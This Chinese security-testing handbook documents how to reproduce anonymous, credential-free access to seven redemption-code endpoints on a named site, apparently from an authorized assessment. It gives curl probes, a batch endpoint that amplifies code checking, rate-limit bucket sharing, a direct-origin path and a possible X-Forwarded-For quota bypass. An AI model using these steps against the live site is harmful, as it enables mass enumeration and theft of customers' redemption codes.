# a.nerver.cc「客户兑换台」匿名 CDK 判定族（复现手册）

## 0. 一句话
Express 应用上除 `/api/admin`、`/api/ext/v1` 之外的**第三套匿名信任域**：7 个兑换/CDK 端点全部零凭据进入业务 handler；`POST /api/redeem/batch` 单请求接受任意长 `cdks` 数组并逐条返回判定结果 → 判定吞吐按数组长度放大；单码族共用同一个 `15 次/900 秒` per-IP 桶，batch 单独 `10 次/900 秒`。

## 1. 前置条件
- 目标 `https://<domain>` 可达（Caddy → Node/Express，HTTP/2）。
- **零账号、零 Cookie、零 Authorization、零 X-API-Key**。
- **必须 `curl --noproxy '*'` 直连**：走平台代理会改写响应长度与文案，造成假阴性。
- 串行间隔 ≥1.7s，避免触发 `15; w=900` 桶。
- 只用自造假码（如 `ZZ-FAKE-<rand>`），不要提交任何真实 CDK。

## 2. 入口自证（先做，避免把 catch-all 401 当路由不存在）

```bash
H=https://<domain>
UA='Mozilla/5.0 ... Chrome/131.0.0.0'
curl -sS --noproxy '*' -A "$UA" -D - "$H/api/public/info"
```
期望：`200` / `content-length: 125` / `ratelimit-policy: 300; w=60`
```json
{"success":true,"data":{"stock":0,"stockByGrade":{"full":0,"basic":0,"partial":11},"slotsUsed":0,"slotsTotal":70,"queued":0}}
```
> 该响应与明文源站 `http://<origin_ip>:<origin_port>` 的同路径响应**逐字节一致**（同 md5），说明两入口同实例、CF/Caddy 层不构成阻断。

## 3. 单码判定口（4 条路 + 取件口，全部零凭据）

```bash
curl -sS --noproxy '*' -A "$UA" -D - "$H/api/cdk/query?cdk=ZZ-FAKE-104933"
curl -sS --noproxy '*' -A "$UA" -D - "$H/api/cdk/otp?cdk=ZZ-FAKE-104933"
curl -sS --noproxy '*' -A "$UA" -D - -X POST "$H/api/verify-cdk" -H 'Content-Type: application/json' -d '{"cdk":"ZZ-FAKE-104933"}'
curl -sS --noproxy '*' -A "$UA" -D - -X POST "$H/api/redeem"     -H 'Content-Type: application/json' -d '{"cdk":"ZZ-FAKE-104933"}'
curl -sS --noproxy '*' -A "$UA" -D - "$H/api/cdk/download?cdk=ZZ-FAKE-104933"
```
期望（前四条）：`404` / `43B` / `{"success":false,"message":"CDK 不存在"}`，且**四条 md5 完全相同**（`9313485b7cea8cd8ce3b260ebd3fecd9`）。
取件口：`404` / `48B` / `{"success":false,"message":"无可下载凭证"}`（语义区分「码无效」与「有码无可下载物」）。

**格式门判据**：`GET /api/cdk/query` **不带 cdk 参数** → 同样 `404/43B`、同 md5 ⇒ 无格式校验，缺参与不存在不可区分。

## 4. 批量放大器（核心判据）

```bash
# 单码基线
curl -sS --noproxy '*' -D - -X POST "$H/api/redeem/batch" -H 'Content-Type: application/json' \
  -d '{"cdks":["ZZ-FAKE-104933"]}'
# → 200 / 92B / ratelimit-policy: 10; w=900
# {"success":true,"data":[{"cdk":"ZZ-FAKE-104933","success":false,"message":"CDK 不存在"}]}

# 多码（3 枚）
curl -sS --noproxy '*' -D - -X POST "$H/api/redeem/batch" -H 'Content-Type: application/json' \
  -d '{"cdks":["ZZ-FAKE-104933","ZZ-FAKE-B41A","ZZ-FAKE-C72D"]}'
# → 200 / 222B，data[] 三条，逐条 cdk + success + message
```
判据：**响应体积随数组长度线性增长、逐条独立判定** ⇒ 不受「1 码/请求」限制，前端亦无上限约束。

## 5. 共享单桶实证

按固定顺序逐条打（每条间隔 ≥1.7s），读响应头：

| 顺序 | 路径 | ratelimit-policy | remaining |
|---|---|---|---|
| 1 | `/api/public/info` | 300; w=60 | 299（独立桶） |
| 2 | `/api/cdk/query?cdk=` | 15; w=900 | 14 |
| 3 | `/api/cdk/otp?cdk=` | 15; w=900 | 13 |
| 4 | `/api/verify-cdk` | 15; w=900 | 12→9 |
| 5 | `/api/redeem` | 15; w=900 | 8 |
| 6 | `/api/cdk/download?cdk=` | 15; w=900 | 7 |
| 7 | `/api/cdk/query`（无参） | 15; w=900 | 6 |
| — | `/api/redeem/batch` | 10; w=900 | 9→8（独立桶） |

判据：**跨 5 条不同路径的 `ratelimit-remaining` 落在同一单调递减序列** ⇒ 整族共用一个 per-IP 配额；单码口耗尽后仍可用 batch 桶继续批量提交。

## 6. 方法错位的坑（重要）
```bash
curl -sS --noproxy '*' -A 'curl/8.18.0' "$H/api/redeem/batch"   # GET
# → 401 / 57B {"success":false,"message":"非预期，请重新登录"}
```
同路由用错方法时落 catch-all 鉴权中间件。**401/57B 只能证明方法维不匹配，不能证明路由未挂载**——判据必须看 `200/400/404` 的业务 JSON。

## 7. 判据速查
| 观测 | 结论 |
|---|---|
| 200 + `stockByGrade`/`slotsTotal` JSON | 库存与并发槽位匿名可见 |
| 404/43B「CDK 不存在」且多条路径同 md5 | 单码判定口匿名可达、无格式门 |
| POST /api/redeem/batch 200 + `data[]` 逐条结果 | 批量判定放大器成立 |
| 多路径 remaining 同序列单调递减 | 全族共享同一 per-IP 桶 |
| 401/57B「非预期，请重新登录」 | 方法不匹配，不是路由不存在 |

## 8. 常见失败原因
1. **走代理**：平台/本机代理会改写响应体与 content-length → 体积、md5、remaining 全部失真。必须 `--noproxy '*'`。
2. **看 401 就判死**：错方法会落统一中间件；换正确方法再判。
3. **只测单条路径就断言「独立限速」**：必须跨 ≥3 条路径记录 remaining 才能证共享桶。
4. **请求过快**：<1.7s 会撞 `15; w=900`，后续全部 429，看起来像「路由被禁」。
5. **用真实 CDK 试**：违反授权边界且会消耗客户资产；只用自造假码。

## 9. 未实证边界（勿当结论）
- 无真实 CDK / 真实邮箱样本，故 `/api/cdk/query` 命中态（active/used/disabled、hasToken）、`/api/redeem` 命中态字段、`/api/cdk/download` 交付物内容均仅有源码契约级证据，非线上实测。
- 本族限速是否按 X-Forwarded-For 分桶未做差分（同源 `/api/ext/v1/register` 的 3600s 冷却桶已被实测按 XFF 分桶，见 kb#28243）——若共用分桶逻辑则可无限续配额，属待验线索。